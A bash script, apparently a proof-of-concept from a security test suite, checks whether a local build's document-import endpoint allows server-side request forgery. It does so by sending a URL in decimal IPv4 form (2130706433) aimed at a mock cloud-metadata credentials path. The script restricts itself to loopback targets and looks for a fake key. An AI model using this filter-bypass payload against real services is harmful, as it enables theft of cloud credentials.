#!/usr/bin/env bash
# Blue case owasp-008: single-target PoC variant "decimal_ipv4".
# Fetch the internal service through the decimal IPv4 form 2130706433.
#
# Usage: decimal_ipv4.sh BASE_URL [META_URL]
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Diagnostics go to stderr. Benign PoC only; loopback targets only
# (docs/RULES_OF_ENGAGEMENT.md).
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "variant: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
Q="'"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
META="${2:-http://127.0.0.1:4208/latest/meta-data/iam/security-credentials/role}"
if ! [[ "$META" =~ ^http://(127\.0\.0\.1|localhost|\[::1\])(:[0-9]{1,5})(/.*)$ ]]; then
  echo "variant: META_URL must be a loopback URL with a port" >&2
  verdict inconclusive
fi
PORT_PART="${BASH_REMATCH[2]}"; PATH_PART="${BASH_REMATCH[3]}"
# The internal service must be up, or a "not reproduced" would mean nothing.
curl -s -o /dev/null --max-time 5 "$META" || verdict inconclusive
URL="http://2130706433${PORT_PART}${PATH_PART}"
ATTACK=$(req -X POST "$BASE/api/documents/import" -H 'Content-Type: application/json' \
  -d "{\"url\":\"$URL\"}") || verdict inconclusive
echo "$ATTACK" | grep -q 'AKIA_FAKE_INTERNAL' && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
